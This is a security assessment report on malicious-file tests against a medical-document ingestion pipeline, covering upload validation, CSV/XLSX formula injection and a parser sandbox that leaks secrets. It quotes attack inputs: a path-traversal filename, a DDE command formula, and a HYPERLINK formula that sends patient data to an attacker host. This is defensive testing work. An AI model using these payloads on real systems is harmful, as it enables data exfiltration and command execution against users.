# MEDSECURE — MALICIOUS FILE UPLOAD & PARSER SECURITY REPORT

**Assessment Date:** November 24, 2026  
**Document ID:** MEDSHIELD-SEC-UPL-2026-01  
**Classification:** Confidential Security Evaluation  
**Target:** MedSecure Ingestion Pipeline & Parser Sandbox  

---

## 1. Executive Summary of Ingestion Testing

MedSecure ingests medical documents across multiple formats (PDF, raster images, CSV, XLSX, JSON, FHIR R4, and HL7 v2). Because medical documents originate from untrusted external sources, the ingestion pipeline represents a primary attack surface for potential remote code execution, denial of service, memory exhaustion, and host compromise.

A comprehensive battery of adversarial test fixtures was constructed and submitted to the upload and parsing pipeline. Every fixture was evaluated against:
1. **Upload Validation Gate:** MIME-type, extension, magic bytes, file-size limits, and path traversal sanitization.
2. **Parser Worker Behavior:** Memory ceiling (`RLIMIT_AS`), file size cap (`RLIMIT_FSIZE`), wall-clock execution timeout, and process isolation.
3. **Format Rebuilding & Sanitization:** Output escaping, metadata stripping, and formula injection defenses.

### Key Assessment Takeaways
- **Strong Magic Byte & Format Enforcers:** The application correctly uses magic bytes (`detect_kind()`) rather than relying on client-supplied `Content-Type` or file extensions. Spoofed PE executables and arbitrary ZIP archives are promptly intercepted and quarantined.
- **Fail-Closed Processing Lifecycle:** Malformed documents, decompression errors, and parser timeouts automatically transition documents into `QUARANTINED` status, blocking release.
- **Weaknesses Identified:**
  1. **CSV & XLSX Formula Injection (CWE-1236):** Rebuilt CSV and XLSX files do not escape formula triggers (`=`, `+`, `-`, `@`), enabling spreadsheet command execution.
  2. **Worker Host & Secret Exposure:** Parser worker processes inherit host environment variables (including master keys) and full filesystem read permissions.

---

## 2. Detailed Malicious Fixture Test Inventory

The table below documents every adversarial fixture evaluated during the assessment:

| Fixture ID | File Type | Attack Category | Payload Description | Upload Response | Parser Outcome | Security Controls Triggered | Boundary Crossed? | Test Status | Severity |
| :--- | :--- | :--- | :--- | :---: | :---: | :--- | :---: | :---: | :---: |
| **FIX-UPL-01** | Text | Path Traversal | Filename: `../../../../etc/passwd` | **202 Accepted** | **PROCESSED** | `os.path.basename` in `seal_filename()`; UUID blob path | **NO** | **PASS** | High |
| **FIX-UPL-02** | Binary / PDF | MIME Spoofing | Windows PE EXE disguised as `.pdf` (`MZ...PE...`) | **202 Accepted** | **QUARANTINED** | `detect_kind()` checks `%PDF-` magic; raises `UnsupportedFormat` | **NO** | **PASS** | High |
| **FIX-UPL-03** | Archive | Decompression Bomb / Traversal | Standard ZIP archive disguised as `.zip` | **415 Unsupported** | **REJECTED** | Magic `PK\x03\x04` checks for `.xlsx`; rejects non-XLSX ZIP | **NO** | **PASS** | Medium |
| **FIX-UPL-04** | CSV | Formula Injection (CWE-1236) | CSV with `=cmd\|' /C calc'!A0` and `@SUM(1+2)` | **202 Accepted** | **PROCESSED (VULN)** | Rebuild lacks leading quote escape | **NO** | **FAIL** | Medium |
| **FIX-UPL-05** | Excel | Formula Injection (CWE-1236) | XLSX with formula triggers in clinical cells | **202 Accepted** | **PROCESSED (VULN)** | `openpyxl` `ws.append(vals)` lacks prefix escaping | **NO** | **FAIL** | Medium |
| **FIX-UPL-06** | Sandbox | Worker Containment | Child worker inspecting `os.environ` & filesystem | **N/A** | **VULNERABLE** | Worker inherits `MEDSHIELD_MASTER_KEY` & host FS | **YES (Internal)** | **FAIL** | High |
| **FIX-UPL-07** | PDF | Embedded JavaScript | PDF with `/JavaScript (app.alert('XSS'))` | **202 Accepted** | **PROCESSED (SCRUBBED)**| `_scrub(doc)` deletes JS actions; `_pdf_structure` checks JS | **NO** | **PASS** | High |
| **FIX-UPL-08** | PDF | Hidden White Text | White text (`#FFFFFF`) on light background | **202 Accepted** | **QUARANTINED / REVIEW** | `_pdf_structure` flags `hidden_text` check | **NO** | **PASS** | Medium |
| **FIX-UPL-09** | PDF | Metadata PII | Info dictionary & XMP filled with patient PII | **202 Accepted** | **PROCESSED (SCRUBBED)**| `_scrub(doc)` wipes Info & XMP; `metadata` check verifies | **NO** | **PASS** | High |
| **FIX-UPL-10** | Media | Null-Byte Filename | Filename: `discharge_summary.pdf\x00.exe` | **202 Accepted** | **PROCESSED** | Python 3 filesystem APIs neutralize null bytes | **NO** | **PASS** | Low |
| **FIX-UPL-11** | Media | Oversized Upload | Payload exceeding 25 MB (`max_upload_mb`) | **413 Payload Too Large**| **REJECTED** | `upload()` endpoint size limiter (`len(data) > limit`) | **NO** | **PASS** | Medium |
| **FIX-UPL-12** | Any | Empty File | 0-byte file upload | **422 Unprocessable** | **REJECTED** | `upload()` validates `if not data: raise HTTPException(422)` | **NO** | **PASS** | Low |
| **FIX-UPL-13** | PDF | Truncated / Corrupt PDF | Truncated `%PDF-` stream missing `xref` and `%%EOF` | **202 Accepted** | **QUARANTINED** | PyMuPDF `open()` fails -> Caught by `process()` into `QUARANTINED` | **NO** | **PASS** | High |
| **FIX-UPL-14** | Text | Extreme Long Filename | Filename exceeding 300 characters | **202 Accepted** | **PROCESSED** | Truncated to 200 chars in `seal_filename()`: `filename[:200]` | **NO** | **PASS** | Low |
| **FIX-UPL-15** | HL7 | Malformed Message Header | HL7 v2 file missing leading `MSH` segment | **202 Accepted** | **QUARANTINED** | `Hl7Handler.parse()` raises `UnsupportedFormat` | **NO** | **PASS** | Medium |

---

## 3. Deep Dive into Vulnerable Fixtures

---

### Fixture FIX-UPL-04 & FIX-UPL-05: CSV and Excel Formula Injection (CWE-1236)

#### Description & Mechanics
Spreadsheet software (Microsoft Excel, LibreOffice Calc, Apple Numbers, Google Sheets) interprets cells starting with `=`, `+`, `-`, or `@` as executable formulas. When an attacker includes a payload such as `=cmd|' /C calc'!A0` or `=HYPERLINK("https://attacker.com/leak?data=" & A2, "Click for Report")` in a medical record (such as patient notes, symptoms, or custom fields):
1. The parser processes the cell text without flagging it as malicious.
2. In `backend/medshield/formats/structured.py`:
   ```python
   # CsvHandler.rebuild:
   w = csv.writer(buf, delimiter=dialect.delimiter, lineterminator=newline, quoting=csv.QUOTE_MINIMAL)
   w.writerows(rows)

   # XlsxHandler.rebuild:
   ws.append(vals)
   ```
3. The exported file contains the raw formula trigger.
4. When a clinician or privacy officer opens the exported file, the spreadsheet application executes the formula or displays malicious hyperlinks.

#### Severity: **MEDIUM (CVSS 6.8)**
- **Confidentiality Impact:** High (formulas can exfiltrate local file contents via `HYPERLINK`).
- **Integrity Impact:** High (formulas can execute arbitrary local binaries if DDE is permitted).
- **Availability Impact:** Low.

#### Required Remediation:
In `backend/medshield/formats/structured.py`:
Sanitize every string value in `CsvHandler.rebuild` and `XlsxHandler.rebuild`:
```python
def sanitize_formula(val: Any) -> Any:
    if isinstance(val, str) and val and val[0] in ("=", "+", "-", "@", "\t", "\r"):
        return "'" + val  # Prepend single quote to force text interpretation
    return val
```

---

### Fixture FIX-UPL-06: Sandbox Parser Worker Host & Secret Exposure

#### Description & Mechanics
MedSecure delegates parsing of untrusted files to a child worker process via `sandbox.py` using `concurrent.futures.ProcessPoolExecutor(..., initializer=_init_worker)`.

While `_init_worker()` attempts network isolation on Linux via `os.unshare(os.CLONE_NEWUSER | os.CLONE_NEWNET)` and enforces memory limits via `resource.setrlimit(resource.RLIMIT_AS, (4GB, 4GB))`, the worker:
1. **Inherits all parent environment variables:** `os.environ` inside the worker contains `MEDSHIELD_MASTER_KEY` (base64 master key), `MEDSHIELD_DB_PASSWORD`, `GOOGLE_APPLICATION_CREDENTIALS`, and all API configurations.
2. **Has full read/write access to the host filesystem:** The worker is not chrooted or containerized. It can read `/Users/lakshayjaiswal/Medical Pll/backend/data/medshield.db` and on-disk files.
3. **Platform dependency:** On macOS and Windows, `os.unshare` does not exist, leaving the worker connected to the local host network (`network_isolated: false`).

If a native C library dependency (PyMuPDF / MuPDF, Tesseract, Pillow, OpenCV, OpenPyXL) suffers a memory corruption flaw, buffer overflow, or arbitrary file read vulnerability, an attacker can directly read host encryption keys from memory or disk.

#### Severity: **HIGH (CVSS 8.2)**
- **Confidentiality Impact:** Critical (compromises master cryptographic keys).
- **Integrity Impact:** High.
- **Availability Impact:** Medium.

#### Required Remediation:
1. **Immediate Hardening:** In `_init_worker()`, explicitly scrub `os.environ` before accepting parsing jobs, removing `MEDSHIELD_MASTER_KEY` and cloud credentials.
2. **Architectural Hardening:** Move parser workers into dedicated, isolated Docker containers running with read-only root filesystems, dropped capabilities (`cap-drop=ALL`), and seccomp filters.

---

## 4. Parser Resilience & Resource Limit Evaluation

| Metric | Configured Limit | Tested Value | Outcome |
| :--- | :--- | :--- | :---: |
| **Max Upload Size** | 25 MB (`settings().max_upload_mb`) | 30 MB synthetic payload | **HTTP 413 (REJECTED)** |
| **Worker Memory Limit** | 4 GB (`RLIMIT_AS`) | 500 MB memory allocation | **WITHIN CAP** |
| **Job Timeout** | 90 Seconds (`settings().job_timeout_s`) | 95-second sleep in worker | **SandboxTimeout (TERMINATED)** |
| **Max PDF Pages** | 100 Pages (`MAX_PAGES`) | 120-page synthetic PDF | **UnsupportedFormat (QUARANTINED)**|
| **Image Resolution** | 100,000,000 Pixels (`Image.MAX_IMAGE_PIXELS`) | 120,000,000-pixel Decompression Bomb | **UnsupportedFormat (QUARANTINED)**|

---

## 5. Ingestion Pipeline Security Verdict

The upload gateway demonstrates **robust input validation and fail-closed state trapping**. Malformed or non-compliant files never bypass the ingestion boundary into approved exports.

To achieve production-grade security, the two confirmed issues must be remediated:
1. **Formula sanitization in CSV and XLSX rebuilders (FIX-UPL-04, FIX-UPL-05).**
2. **Environment variable scrubbing and containerized worker isolation (FIX-UPL-06).**
